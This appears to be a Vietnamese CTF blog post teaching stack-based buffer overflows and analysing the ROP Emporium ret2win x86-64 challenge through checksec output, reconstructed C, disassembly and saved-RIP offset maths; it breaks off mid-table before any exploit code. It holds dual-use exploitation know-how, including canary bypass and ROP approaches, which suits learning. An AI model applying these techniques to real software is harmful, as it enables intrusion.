---
title: "Stack-based Buffer Overflow"
date: 2026-12-30 12:00:00 +0700
categories: [Capture Flag, Pwn]
tags: [ctf, pwn, stack, buffer-overflow, ret2win, cwe-121]
math: true
image:
  path: /assets/img/posts/stack-based-buffer-overflow.png
  alt: Stack-based Buffer Overflow
  fit: contain
---

## Định nghĩa

### Buffer và tràn buffer

- **Buffer (vùng đệm)** là một vùng nhớ liên tiếp có kích thước cố định, dùng để chứa dữ liệu như mảng `char buf[32]`, chuỗi nhập từ bàn phím, mảng số, ...
- **Buffer overflow (tràn buffer)** xảy ra khi chương trình ghi nhiều byte hơn kích thước thật của buffer. Các byte dư không biến mất mà ghi tiếp sang vùng nhớ nằm cạnh buffer đó.
- **Stack-based buffer overflow** là trường hợp buffer bị tràn nằm trên **stack** — thường là biến cục bộ được khai báo trong một hàm (`char buf[32];`). Vùng nhớ ngay sau buffer trên stack chứa dữ liệu điều khiển luồng của chương trình như saved RBP, stack canary, saved RIP (return address). Vì vậy ghi tràn buffer trên stack có thể dẫn tới việc đổi luồng thực thi: chương trình không quay về hàm gọi như bình thường mà nhảy tới địa chỉ do người gửi payload chọn.
- Ngược lại, **heap-based buffer overflow** là tràn buffer được cấp phát động trên heap (`malloc`, `calloc`, `new`, ...). Vùng nhớ bị ghi đè khi đó là metadata của các chunk hoặc object nằm kế bên.

Trong bài này, mục tiêu cụ thể là **ret2win**: lợi dụng tràn buffer để ghi đè saved RIP bằng địa chỉ của một hàm đã có sẵn trong binary (`ret2win()` trong challenge ROP Emporium `ret2win`), khiến chương trình nhảy vào đó và đọc flag.

### Stack, stack frame và đỉnh stack

- **Stack (ngăn xếp)** là vùng nhớ được dành riêng cho mỗi luồng thực thi, hoạt động theo kiểu LIFO (last in, first out): dữ liệu được thêm vào và lấy ra ở cùng một đầu. Trên x86-64, stack **mọc xuống địa chỉ thấp hơn**: thêm dữ liệu thì địa chỉ giảm, lấy dữ liệu ra thì địa chỉ tăng.
- **Đỉnh stack (top of stack)** là phần tử đang nằm trên cùng của stack, tức phần tử ở **địa chỉ thấp nhất** đang được dùng. Không có thanh ghi nào tên là "top"; **thanh ghi RSP chính là thanh ghi giữ địa chỉ đỉnh stack**.
- **Stack frame (khung stack)** là phần stack được dành cho một lời gọi hàm. Khi hàm được gọi, chương trình tạo frame mới cho hàm đó; khi hàm trả về, frame bị tháo ra. Một frame thường gồm:
  - địa chỉ trả về (**return address** / saved RIP): địa chỉ instruction ngay sau lệnh `call`, để hàm biết quay về đâu khi chạy xong;
  - **saved RBP**: giá trị RBP của hàm gọi, được lưu lại để khôi phục khi hàm hiện tại kết thúc;
  - các biến cục bộ (ví dụ `char buf[32]`);
  - stack canary nếu chương trình được bật bảo vệ canary.

Sơ đồ tổng quát của một stack frame trên x86-64 (địa chỉ cao ở trên, địa chỉ thấp ở dưới):

```text
        địa chỉ cao
  +------------------------------+
  | stack của hàm gọi (caller)   |
  +------------------------------+
  | return address (saved RIP)   |  <- [rbp + 8]
  +------------------------------+
  | saved RBP                    |  <- [rbp]
  +------------------------------+
  | canary (nếu có)              |  <- thường ở [rbp - 8]
  +------------------------------+
  | biến cục bộ (buf[32], ...)   |  <- [rbp - X ... rbp - 1]
  +------------------------------+
        địa chỉ thấp              <- RSP (đỉnh stack)
```

Cần phân biệt hai chiều:

- Chiều stack mọc: khi gọi hàm mới, frame mới được đặt ở địa chỉ **thấp hơn** frame cũ.
- Chiều ghi dữ liệu vào buffer: `read(0, buf, 0x38)` ghi lần lượt `buf[0]`, `buf[1]`, ... nên địa chỉ **tăng dần**. Nếu buffer nằm ở `rbp - 0x20`, ghi quá 32 byte sẽ đi lên phía địa chỉ cao hơn: đè saved RBP rồi tới saved RIP.

### Thanh ghi và các lệnh liên quan

**Thanh ghi (register)** là các ô lưu trữ nhỏ, tốc độ rất cao nằm ngay trong CPU. Chúng giữ địa chỉ, tham số hàm, kết quả tính toán tạm thời, ... x86-64 có 16 thanh ghi đa dụng 64-bit (RAX, RBX, RCX, RDX, RSI, RDI, RBP, RSP, R8–R15) cùng RIP và RFLAGS. Các tên như `EAX`, `EDI`, `ESI`, `EDX`, `ESP`, `EBP` là phần 32-bit thấp của thanh ghi 64-bit tương ứng.

Các thanh ghi xuất hiện trong bài:

| Thanh ghi | Tên đầy đủ | Nhiệm vụ | Ví dụ trong challenge |
| --- | --- | --- | --- |
| `RIP` | Instruction Pointer | Con trỏ lệnh: giữ địa chỉ của instruction tiếp theo CPU sẽ thực thi. Sau mỗi lệnh, RIP tự tăng lên lệnh kế; lệnh nhảy, `call`, `ret` thay đổi RIP. Ai điều khiển được RIP thì điều khiển được luồng chương trình. | `pwnme` đang đứng ở `ret` (`0x400755`); sau `ret`, RIP được nạp giá trị saved RIP. |
| `RSP` | Stack Pointer | Con trỏ đỉnh stack: giữ địa chỉ phần tử trên cùng (thấp nhất) của stack. `push` giảm RSP đi 8, `pop` tăng RSP thêm 8; `call`/`ret` cũng thay đổi RSP. | Sau prologue của `pwnme`, RSP = RBP - 0x20, trỏ vào đầu buffer `buf`. |
| `RBP` | Base Pointer (frame pointer) | Mốc của stack frame hiện tại. Biến cục bộ nằm ở địa chỉ thấp hơn RBP (`[rbp - offset]`); saved RBP ở `[rbp]`; return address ở `[rbp + 8]`. Nhờ RBP, code truy cập biến cục bộ bằng offset cố định dù RSP thay đổi khi gọi hàm khác. | `buf` ở `[rbp - 0x20]`; saved RBP ở `[rbp]`; saved RIP ở `[rbp + 8]`. |
| `RDI` | arg 1 (Destination Index) | Tham số thứ nhất của hàm theo System V AMD64 ABI. | `read(0, buf, 0x38)`: RDI = 0 (fd của stdin). `printf("> ")`: RDI = địa chỉ chuỗi format `"> "`. |
| `RSI` | arg 2 (Source Index) | Tham số thứ hai của hàm. | `read`: RSI = địa chỉ `buf` (buffer nhận dữ liệu). `memset`: RSI = 0 (giá trị cần điền). |
| `RDX` | arg 3 (Data) | Tham số thứ ba của hàm. | `read`: RDX = `0x38` = 56 (số byte tối đa được đọc). `memset`: RDX = `0x20` = 32 (số byte cần điền). |
| `RAX` | Accumulator | Giá trị trả về của hàm; cũng dùng làm thanh ghi tạm. | `read` trả số byte đã đọc vào RAX; trước khi gọi `printf` (hàm variadic), `eax = 0` báo không có tham số vector nào trong các thanh ghi XMM; `main` trả 0 qua EAX. |
| `RCX`, `R8`, `R9` | arg 4, 5, 6 | Các tham số tiếp theo của hàm; bài này không dùng tới. | — |

Một số lệnh quan trọng (chú ý `ret` là **lệnh**, không phải thanh ghi):

| Lệnh | Ý nghĩa | Thay đổi RSP/RBP/RIP |
| --- | --- | --- |
| `push src` | Giảm RSP 8 byte rồi ghi `src` vào `[RSP]`. | RSP -= 8 |
| `pop dst` | Đọc 8 byte tại `[RSP]` vào `dst`, sau đó tăng RSP 8 byte. | RSP += 8 |
| `call target` | Đẩy địa chỉ instruction ngay sau `call` (return address) lên stack rồi nhảy tới `target`. | RSP -= 8; RIP = target |
| `ret` | Pop 8 byte tại đỉnh stack (`[RSP]`) vào RIP, sau đó tăng RSP 8 byte. Đây là lệnh kết thúc hàm và quay về nơi gọi. | RIP = `[RSP]`; RSP += 8 |
| `leave` | Tương đương `mov rsp, rbp; pop rbp`: đưa RSP về đáy frame, bỏ vùng biến cục bộ, khôi phục saved RBP. | RSP = RBP; pop RBP |
| `sub rsp, imm` | Trừ RSP để cấp phát vùng nhớ cục bộ. | RSP -= imm |
| `lea rax, [rbp - 0x20]` | Load Effective Address: tính địa chỉ `rbp - 0x20` rồi cất vào RAX, không đọc nội dung bộ nhớ tại địa chỉ đó. | Không đổi RSP/RBP/RIP |

Vài điểm cần nhớ thêm:

- **Little-endian**: x86-64 lưu số nhiều byte theo thứ tự byte thấp trước. Địa chỉ `0x400756` (`ret2win`) khi ghi xuống bộ nhớ thành 8 byte `56 07 40 00 00 00 00 00`. Khi ta ghi đè saved RIP bằng `p64(0x400756)`, byte `56` nằm ở offset thấp nhất, rồi mới tới `07`, `40`, và các byte `00` phía sau.
- **`read@plt`, `printf@plt`, ...** là các stub trong PLT (Procedure Linkage Table) giúp gọi hàm trong thư viện động libc. Về quy ước gọi hàm, gọi `read@plt` giống hệt gọi `read`: tham số vẫn nằm ở RDI, RSI, RDX.
- **Caller-saved và callee-saved**: theo ABI, các thanh ghi `RBX`, `RBP`, `RSP`, `R12`–`R15` phải được hàm bị gọi (callee) giữ nguyên trước khi trả về; còn `RAX`, `RCX`, `RDX`, `RSI`, `RDI`, `R8`–`R11` là caller-saved, hàm được phép ghi đè. Vì vậy `pwnme` (và mọi hàm) phải `push rbp` để lưu RBP của hàm gọi và `pop rbp` để khôi phục trước khi return.

### Quy ước gọi hàm System V AMD64 ABI

Trên Linux x86-64, chương trình C tuân theo **System V AMD64 ABI**:

- 6 tham số nguyên/đầu tiên được truyền qua thanh ghi theo thứ tự `RDI`, `RSI`, `RDX`, `RCX`, `R8`, `R9`; các tham số còn lại đẩy lên stack.
- Giá trị trả về nằm ở `RAX`.
- Ngay khi vào một hàm (sau khi lệnh `call` đã đẩy return address 8 byte lên stack), ABI yêu cầu `RSP % 16 == 8`. Tương đương: ngay **trước** lệnh `call`, RSP phải chia hết cho 16. Chi tiết này quyết định vì sao exploit 64-bit đôi khi phải thêm một `ret` gadget để căn lại stack.
- Giữa các lần gọi hàm, callee phải bảo toàn `RSP`, `RBP` và các thanh ghi callee-saved. Đó là lý do mỗi frame có phần lưu **saved RBP** trên stack.

## Nguyên lí hoạt động

### Một lời gọi hàm diễn ra thế nào?

Đi theo đúng thứ tự các bước khi `pwnme` được gọi từ `main` và chạy xong (đây là các hàm thật trong binary `ret2win` sẽ phân tích ở dưới). Giả sử ngay sau khi lệnh `call pwnme` thực hiện xong, `RSP = S` (với `S % 16 == 8`) và tại `[S]` đã có return address `0x4006d7` để quay lại `main`:

| Bước | Lệnh | RSP | RBP | RIP | Điều gì thay đổi trên stack |
| --- | --- | --- | --- | --- | --- |
| 1. Vào `pwnme` | (sau `call pwnme`) | `S` | RBP của `main` | `0x4006e8` | `[S]` chứa return address `0x4006d7` về `main` |
| 2. Lưu RBP cũ | `push rbp` | `S - 8` | RBP của `main` | `pwnme` | `[S - 8]` = RBP cũ, tức **saved RBP** |
| 3. Chốt frame | `mov rbp, rsp` | `S - 8` | `S - 8` | `pwnme` | RBP trỏ vào saved RBP; saved RIP nằm ở `[RBP + 8]` = `[S]` |
| 4. Cấp biến cục bộ | `sub rsp, 0x20` | `S - 40` | `S - 8` | `pwnme` | Dành 32 byte cho `buf[32]`, bắt đầu từ `RBP - 0x20` (cũng là `S - 40`) |
| 5. Gọi hàm con | `mov edi/esi/edx, ...`; `call read@plt` | `S - 48` khi vào `read`, trở lại `S - 40` khi `read` ret | không đổi | nhảy vào `read` rồi quay lại `0x400749` | `call` đẩy return address vào stack; `read` ghi dữ liệu vào `[RSI]`; `ret` của `read` pop return address |
| 6. Dọn frame | `leave` | về `S` | được pop thành saved RBP | `pwnme` | `mov rsp, rbp` bỏ vùng locals; `pop rbp` lấy saved RBP, RSP trỏ vào saved RIP |
| 7. Trả về | `ret` | `S + 8` | RBP của `main` | `[S]` = `0x4006d7` | Pop saved RIP vào RIP, CPU quay lại instruction sau `call pwnme` trong `main` |

Chi tiết từng bước:

1. **Trước khi gọi**: hàm gọi đặt tham số vào `RDI`, `RSI`, `RDX`, ... theo thứ tự ABI. Với `main(int argc, char **argv, char **envp)`, `argc` nằm ở `EDI`, `argv` ở `RSI`, `envp` ở `RDX`. Riêng `pwnme(void)` không có tham số nên `main` chỉ cần `call pwnme`.
2. **`call`**: CPU đẩy địa chỉ instruction kế tiếp (return address) lên stack rồi đổi RIP thành địa chỉ hàm đích. Return address chính là thứ cho phép hàm quay về đúng chỗ sau khi chạy xong.
3. **Prologue**: `push rbp` lưu RBP của hàm gọi xuống stack; `mov rbp, rsp` lấy vị trí này làm mốc frame; `sub rsp, 0x20` dời đỉnh stack xuống để chừa chỗ cho biến cục bộ. Từ đây, mọi biến cục bộ của hàm được truy cập theo `[rbp - offset]` còn tham số/return address theo `[rbp + offset]`.
4. **Thân hàm**: mỗi lần gọi hàm con, ta đưa tham số vào các thanh ghi rồi `call`. Bên trong hàm con, `RSP` tạm thời thấp hơn nữa để chứa frame của nó; khi hàm con `ret`, RSP trở lại như trước và kết quả nằm ở RAX. RBP của `pwnme` vẫn giữ nguyên nhờ ABI callee-saved.
5. **Epilogue**: `leave` đưa `RSP = RBP` (bỏ toàn bộ locals), rồi `pop rbp` lấy saved RBP khôi phục vào RBP. Lúc này `RSP` trỏ đúng vào saved RIP. Cuối cùng `ret` pop 8 byte tại `[RSP]` vào RIP, RSP cộng thêm 8, chương trình quay lại `main`.

### Tràn buffer trên stack ghi đè cái gì?

Trong `pwnme` của challenge, biến cục bộ là `char buf[32]` nằm ở `rbp - 0x20`, và chương trình gọi `read(0, buf, 0x38)` — đọc tối đa 56 byte vào buffer 32 byte. Dữ liệu ghi từ địa chỉ thấp lên cao lần lượt:

- 32 byte đầu (payload offset `0..31`) lấp đầy `buf[32]`.
- Byte `32..39` (offset `0x20..0x27`) đi tiếp vào **saved RBP** nằm tại `[rbp]`.
- Byte `40..47` (offset `0x28..0x2f`) đi tiếp vào **saved RIP** nằm tại `[rbp + 8]`.
- Byte `48..55` (offset `0x30..0x37`) là 8 byte cuối mà `read` chịu đọc — rơi vào vùng stack của hàm gọi. 8 byte này rất quan trọng vì nó đủ chỗ để đặt thêm địa chỉ `ret2win` khi ta chèn một gadget `ret` trước đó.
- Byte thứ 56 trở đi **không được ghi** vì `read` đã đọc đủ `0x38` byte.

Khi `pwnme` chạy tới `leave`, lệnh này dùng **thanh ghi RBP** (không phải saved RBP) để đặt lại RSP, sau đó pop giá trị saved RBP từ stack vào RBP. Saved RBP bị ghi đè làm RBP của hàm gọi thay đổi khi quay về (thường gây crash ngầm nếu hàm gọi còn dùng RBP), nhưng bản thân nó không phải giá trị được nạp vào RIP. Thứ được nạp vào RIP là **saved RIP** ở `[rbp + 8]`, do lệnh `ret` pop ra.

Vì vậy, nếu ghi đè 8 byte saved RIP bằng một địa chỉ hợp lệ, ta điều khiển được RIP ngay lúc `pwnme` return. Các hướng khai thác thường gặp:

- **Ret2win**: nhảy vào một hàm đã có sẵn trong binary (như `ret2win()` đọc flag). Đây là hướng dùng trong bài này.
- **ROP (gadget chain)**: nếu không có hàm đích thuận tiện, ghép các đoạn code ngắn kết thúc bằng `ret` (gadget) để set thanh ghi rồi gọi hàm hệ thống.
- **Ret2libc**: nhảy vào hàm trong libc (ví dụ `system`) sau khi leak được địa chỉ libc.
- **Shellcode trên stack**: chỉ khả thi khi NX tắt và biết địa chỉ stack.

### Cách tính offset tới saved RIP

Nếu buffer bắt đầu ở `rbp - X` thì từ đầu buffer tới saved RBP có `X` byte, saved RIP nằm ngay sau đó 8 byte:

$$\text{offset}(\text{saved RIP}) = X + 8.$$

Với `buf[32]` ở `rbp - 0x20`, `X = 0x20 = 32`, nên offset tới saved RIP là `32 + 8 = 40` (`0x28`).

Khi bật stack canary, compiler chèn canary (thường ở `rbp - 8`) nằm giữa buffer và saved RBP, đồng thời có thể thêm padding để căn chỉnh nên buffer bị dời xuống thấp hơn. Ví dụ khi thử biên dịch một hàm có `char buf[32]` với GCC 13 `-O0 -fstack-protector-strong`, buffer nằm ở `rbp - 0x30` (có thêm 8 byte padding), canary ở `rbp - 0x8` (offset `40..47` tính từ đầu buffer), saved RBP ở offset `48..55`, saved RIP ở offset `56..63` — offset saved RIP tăng lên 56. Layout phụ thuộc compiler và flag nên luôn kiểm tra disassembly thay vì học thuộc con số.

## Các cơ chế bảo vệ liên quan

Trước khi phân tích challenge, cần nắm các cơ chế sau vì `checksec` sẽ hiển thị chúng và mỗi cơ chế thay đổi cách khai thác.

### ASLR (Address Space Layout Randomization)

- **ASLR** là cơ chế của hệ điều hành: mỗi lần chạy chương trình, kernel random hóa **địa chỉ base** của các vùng nhớ như stack, heap, thư viện động (libc), vùng mmap, và cả vùng code nếu binary là PIE. Nhờ vậy địa chỉ cụ thể trong stack/libc thay đổi giữa các lần chạy, attacker không thể hard-code địa chỉ.
- Trên Linux, mức ASLR nằm ở `/proc/sys/kernel/randomize_va_space`: `0` tắt, `1` conservative, `2` bật đầy đủ (mặc định trên đa số bản Linux hiện nay).
- Lưu ý khi debug: GDB thường tắt ASLR cho tiến trình con để dễ tái lập; muốn debug đúng như thực tế có thể dùng `set disable-randomization off`.
- ASLR **không làm đổi offset** giữa các thành phần bên trong cùng một binary/libc; nó chỉ làm đổi địa chỉ base.

### PIE (Position Independent Executable)

- **PIE** là thuộc tính của binary: mã được biên dịch để có thể nạp ở địa chỉ base bất kỳ (thường dùng `-fPIE -pie`, nhiều distro bật mặc định). Khi PIE bật và ASLR bật, base của binary bị random hóa, nên địa chỉ hàm trong binary là `base + offset` — ví dụ `ret2win` = `base + 0x756`, không còn là hằng số.
- **No PIE** (`-no-pie`): binary được nạp cố định, thường ở `0x400000`. `checksec` hiển thị `PIE: No PIE (0x400000)`, và địa chỉ `ret2win` là cố định.
- Phân biệt rõ: **PIE là thuộc tính của file binary**, còn **ASLR là cơ chế của hệ điều hành**. Binary no-PIE vẫn chịu ASLR ở stack/libc/heap; binary PIE khi ASLR tắt (hoặc `setarch -R`) thì base vẫn có thể cố định.
- Khi PIE bật, muốn nhảy vào một hàm trong binary phải **leak** một địa chỉ code/thư viện trước (qua buffer over-read, format string, ...) để tính base. Trong bài này binary no-PIE nên không cần leak cho `ret2win`.

### Stack canary

- **Stack canary** là một giá trị ngẫu nhiên (8 byte trên x86-64) được đặt giữa vùng biến cục bộ và saved RBP, thường ở `[rbp - 8]`. Giá trị gốc được lưu trong thread-local storage; trên glibc x86-64 thường đọc từ `fs:0x28`. Byte thấp nhất của canary thường là `0x00`.
- Ở prologue, compiler chép canary vào stack frame. Trước khi `leave` và `ret`, compiler so sánh canary trên stack với giá trị gốc ở `fs:0x28`. Nếu khác (tức buffer overflow đã ghi đè qua canary), chương trình gọi `__stack_chk_fail()` → in `*** stack smashing detected ***` và abort (SIGABRT) trước khi kịp dùng saved RIP.
- Vì canary nằm giữa buffer và saved RBP, muốn ghi tới saved RIP bắt buộc phải đi qua 8 byte canary. Các hướng vượt thường gặp: leak canary (buffer over-read, format string), brute force từng byte nếu server fork giữ nguyên canary, hoặc giữ nguyên canary nếu đã biết, hoặc dùng lỗi ghi khác để đổi GOT/`__stack_chk_fail`. Byte thấp `0x00` khiến các hàm copy chuỗi như `strcpy` dừng lại ở đó, nhưng `read` thì không.
- Binary `ret2win` của ROP Emporium không có canary (`No canary found`).

### NX (No eXecute)

- **NX** (tên khác trên Windows là DEP) đánh dấu các vùng nhớ như stack và heap là **không có quyền thực thi**. CPU có thể đọc/ghi dữ liệu ở đó nhưng nếu RIP cố fetch instruction từ stack thì sẽ fault.
- Khi NX bật: không thể đặt shellcode trong `buf` rồi nhảy vào stack; hướng đi là nhảy vào code đã có quyền thực thi (`.text` của binary hoặc libc) — ret2win, ROP, ret2libc.
- Khi NX tắt (`-z execstack`): có thể đặt shellcode sau saved RIP rồi nhảy vào buffer — khả thi nếu biết địa chỉ stack (hoặc brute force).
- Challenge trong bài có `NX enabled`, nhưng ret2win vẫn hoạt động vì `ret2win` nằm trong vùng code thực thi của binary.

### RELRO (RELocation Read-Only)

- **RELRO** bảo vệ bảng GOT — nơi lưu địa chỉ các hàm libc sau khi dynamic linker resolve.
- **Partial RELRO**: một phần GOT vẫn ghi được (đặc biệt `.got.plt`), phù hợp với các kỹ thuật ghi đè GOT/ret2dlresolve.
- **Full RELRO**: dynamic linker resolve hết các symbol ngay khi khởi động (`BIND_NOW`) rồi đánh dấu toàn bộ GOT thành read-only.
- Challenge này chỉ ở mức Partial RELRO, nhưng hướng ret2win không cần tới GOT nên không ảnh hưởng.

### Stack alignment 16 byte

Theo ABI System V AMD64, trước mỗi lệnh `call`, RSP phải chia hết cho 16; `call` đẩy return address 8 byte nên lúc vào hàm, `RSP % 16 == 8`. Nếu ta nhảy trực tiếp vào một hàm bằng lệnh `ret` (không qua `call`), RSP có thể sai alignment; nhiều hàm libc dùng lệnh SSE (`movaps`, ...) yêu cầu địa chỉ 16-byte aligned, sai alignment sẽ gây SIGSEGV. Cách xử lý phổ biến là thêm một gadget `ret` trước đích nhảy để RSP tiêu thêm 8 byte, được trình bày cụ thể ở phần exploit.

## Challenge: ROP Emporium - ret2win (x86_64)

### Đề bài

[ROP Emporium](https://ropemporium.com/) là bộ challenge luyện ROP công khai, và **ret2win** là bài mở đầu (bài này phân tích bản x86_64). Mô tả trên trang challenge:

> Locate a method that you want to call within the binary. Call it by overwriting a saved return address on the stack.

- Trang challenge: [https://ropemporium.com/challenge/ret2win.html](https://ropemporium.com/challenge/ret2win.html)
- Binary x86_64: [https://ropemporium.com/binary/ret2win.zip](https://ropemporium.com/binary/ret2win.zip)
- File zip gồm binary `ret2win` và `flag.txt`. Bản tải về có flag mẫu `ROPE{a_placeholder_32byte_flag!}`; trên server remote là flag thật. Mục tiêu của challenge là in nội dung `flag.txt`. Ngoài x86_64 còn có bản x86, ARMv5, MIPS với cùng ý tưởng.

Kiểm tra binary tải về:

```text
$ file ret2win
ret2win: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=19abc0b3bb228157af55b8e16af7316d54ab0597, not stripped

$ checksec --file=ret2win
[*] '/home/ctf/ret2win'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

| Trường | Giá trị | Ý nghĩa trong challenge này |
| --- | --- | --- |
| Arch | `amd64-64-little` | x86-64, ô stack 8 byte, little-endian, tham số ở RDI/RSI/RDX... |
| RELRO | Partial RELRO | GOT còn ghi được một phần; hướng ret2win không cần GOT |
| Stack | No canary found | Không có canary giữa `buf` và saved RBP → ghi tràn thẳng tới saved RIP được |
| NX | NX enabled | Stack không thực thi → không dùng shellcode trên stack, chuyển sang ret2win/ROP |
| PIE | No PIE (0x400000) | Địa chỉ code cố định, `ret2win` luôn ở `0x400756`, gadget `ret` ở `0x40053e`, không cần leak base |
| Stripped | No | Còn symbol, thấy được `pwnme` và `ret2win` bằng `nm` hoặc `objdump` |

Tìm các symbol và chuỗi đáng chú ý:

```text
$ nm ret2win | grep -E ' (pwnme|ret2win|main)$'
0000000000400697 T main
00000000004006e8 t pwnme
0000000000400756 t ret2win

$ strings -a ret2win | grep -E 'Well done|flag'
Well done! Here's your flag:
/bin/cat flag.txt
```

Có hàm `pwnme`, có hàm `ret2win` và chuỗi `/bin/cat flag.txt`; gần như chắc chắn mục tiêu là nhảy vào `ret2win`. Lưu ý: dù binary no-PIE, **ASLR vẫn bật** cho stack và libc; chỉ vùng code của binary là cố định, và ret2win không cần biết địa chỉ stack/libc nên ASLR không cản trở.

File zip không kèm source. Dịch ngược ba hàm từ disassembly bên dưới cho ra đoạn C tương đương sau (đây là mã dựng lại để dễ theo dõi luồng, không phải source gốc của tác giả):

```c
// Reconstructed from the disassembly (not the original source)
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

void pwnme(void) {
    char buf[32];

    memset(buf, 0, sizeof(buf));
    puts("For my first trick, I will attempt to fit 56 bytes of user input into 32 bytes of stack buffer!");
    puts("What could possibly go wrong?");
    puts("You there, may I have your input please? And don't worry about null bytes, we're using read()!\n");
    printf("> ");
    read(0, buf, 0x38);   // 56 bytes into a 32-byte buffer
    puts("Thank you!");
}

void ret2win(void) {
    puts("Well done! Here's your flag:");
    system("/bin/cat flag.txt");
}

int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    puts("ret2win by ROP Emporium");
    puts("x86_64\n");
    pwnme();
    puts("Exiting");
    return 0;
}
```

### Disassembly của `main`, `pwnme` và `ret2win`

Dùng `objdump -d -M intel ret2win` (lược bớt cột mã máy và thêm comment `#` cho dễ đọc):

```text
0000000000400697 <main>:
  400697: push   rbp
  400698: mov    rbp,rsp
  40069b: mov    rax,QWORD PTR [rip+0x2009b6]   # 601058 <stdout@GLIBC_2.2.5>
  4006a2: mov    ecx,0x0
  4006a7: mov    edx,0x2                        # _IONBF
  4006ac: mov    esi,0x0
  4006b1: mov    rdi,rax                        # stdout
  4006b4: call   4005a0 <setvbuf@plt>
  4006b9: mov    edi,0x400808                   # "ret2win by ROP Emporium"
  4006be: call   400550 <puts@plt>
  4006c3: mov    edi,0x400820                   # "x86_64\n"
  4006c8: call   400550 <puts@plt>
  4006cd: mov    eax,0x0
  4006d2: call   4006e8 <pwnme>
  4006d7: mov    edi,0x400828                   # "Exiting"
  4006dc: call   400550 <puts@plt>
  4006e1: mov    eax,0x0
  4006e6: pop    rbp
  4006e7: ret

00000000004006e8 <pwnme>:
  4006e8: push   rbp
  4006e9: mov    rbp,rsp
  4006ec: sub    rsp,0x20                       # buf[32] at rbp-0x20
  4006f0: lea    rax,[rbp-0x20]
  4006f4: mov    edx,0x20                       # size = 32
  4006f9: mov    esi,0x0                        # value = 0
  4006fe: mov    rdi,rax                        # dst = buf
  400701: call   400580 <memset@plt>
  400706: mov    edi,0x400838                   # "For my first trick, ..."
  40070b: call   400550 <puts@plt>
  400710: mov    edi,0x400898                   # "What could possibly go wrong?"
  400715: call   400550 <puts@plt>
  40071a: mov    edi,0x4008b8                   # "You there, ... read()!\n"
  40071f: call   400550 <puts@plt>
  400724: mov    edi,0x400918                   # "> "
  400729: mov    eax,0x0
  40072e: call   400570 <printf@plt>
  400733: lea    rax,[rbp-0x20]                 # rax = &buf[0]
  400737: mov    edx,0x38                       # 56 bytes
  40073c: mov    rsi,rax                        # rsi = &buf[0]
  40073f: mov    edi,0x0                        # rdi = stdin
  400744: call   400590 <read@plt>
  400749: mov    edi,0x40091b                   # "Thank you!"
  40074e: call   400550 <puts@plt>
  400753: nop
  400754: leave
  400755: ret

0000000000400756 <ret2win>:
  400756: push   rbp
  400757: mov    rbp,rsp
  40075a: mov    edi,0x400926                   # "Well done! Here's your flag:"
  40075f: call   400550 <puts@plt>
  400764: mov    edi,0x400943                   # "/bin/cat flag.txt"
  400769: call   400560 <system@plt>
  40076e: nop
  40076f: pop    rbp
  400770: ret
```

Đọc từng đoạn và để ý vai trò từng thanh ghi:

- **`main` (`0x400697`)**: set stdout thành unbuffered (`setvbuf(stdout, NULL, _IONBF, 0)`), in banner bằng `puts`, rồi `call pwnme`. Sau khi `pwnme` trả về, `main` in `"Exiting"` rồi return.
- **Prologue của `pwnme` (`0x4006e8`–`0x4006ec`)**: `push rbp` lưu RBP của `main` xuống stack (saved RBP); `mov rbp, rsp` chốt mốc frame; `sub rsp, 0x20` dời RSP xuống 32 byte để cấp chỗ cho `buf[32]`. Vì vậy `buf` bắt đầu ở `rbp - 0x20` và chiếm `rbp - 0x20` .. `rbp - 0x1`.
- **`memset(buf, 0, 32)` (`0x4006f0`–`0x400701`)**: `rdi = &buf[0]`, `esi = 0`, `edx = 0x20` (32 byte), gọi `memset@plt` để xóa vùng nhớ ban đầu.
- **Các câu `puts` và `printf("> ")` (`0x400706`–`0x40072e`)**: `puts` nhận con trỏ chuỗi ở `RDI`; `printf` nhận format `"> "` ở `RDI` (địa chỉ `0x400918`), `eax = 0` vì `printf` là hàm variadic.
- **`read(0, buf, 0x38)` (`0x400733`–`0x400744`)**:
  - `lea rax, [rbp-0x20]`: tính địa chỉ `buf[0]` cất vào RAX.
  - `mov edx, 0x38`: tham số thứ 3 (RDX) = `0x38` = 56 byte.
  - `mov rsi, rax`: tham số thứ 2 (RSI) = `&buf[0]` — buffer nhận dữ liệu.
  - `mov edi, 0x0`: tham số thứ 1 (RDI) = 0 — fd của stdin.
  - `call read@plt`: `call` đẩy return address `0x400749` lên stack rồi nhảy vào `read`; kernel copy tối đa 56 byte từ stdin vào vùng nhớ bắt đầu tại `buf[0]`. Đây chính là lỗi: `read` không biết vùng đệm thật chỉ có 32 byte. Chỉ số `0x38 = 56` cũng là chi tiết đáng chú ý: vừa đủ để ghi đè saved RBP + saved RIP và còn dư 8 byte cho một mắt xích nữa.
- **Cuối `pwnme` (`0x400749`–`0x400755`)**: in `"Thank you!"`, `leave` (`mov rsp, rbp; pop rbp`) rồi `ret` pop saved RIP vào RIP. Nếu saved RIP bình thường, RIP quay về `main` tại `0x4006d7`; nếu bị ghi đè, RIP nhảy tới địa chỉ ta chọn.
- **`ret2win` (`0x400756`)**: `puts("Well done! Here's your flag:")` với `RDI = 0x400926`, sau đó `mov edi, 0x400943` đưa địa chỉ chuỗi `"/bin/cat flag.txt"` vào `RDI` — tham số thứ nhất của `system@plt` — rồi gọi `system`. Hàm `ret2win` không cần tham số truyền vào; nó tự set `RDI` từ `.rodata` rồi gọi `system("/bin/cat flag.txt")`, in flag ra stdout.

### Stack frame của `pwnme`

<p align="center">
  <img src="/assets/img/posts/stack-based-buffer-overflow/stack-frame.svg" alt="Stack frame của pwnme trong ret2win: buf[32] ở rbp-0x20, saved RBP ở rbp, saved RIP ở rbp+0x08" width="1000" height="470">
  <br>
  <em>Hình 1. Stack frame của pwnme() trong binary ret2win (ROP Emporium, x86_64). read(0, buf, 0x38) ghi tối đa 56 byte từ buf[0] đi lên địa chỉ cao hơn: offset 40 tới saved RIP, còn 8 byte cuối dùng cho mắt xích ret gadget.</em>
</p>

Bảng ánh xạ offset của payload (khi không có canary):

| Offset trong payload | Vùng bị ghi | Ghi chú |
| --- | --- | --- |
| `0..31` | `buf[0..31]` | Nằm trong buffer, byte 0 ghi vào `buf[0]`, ... |
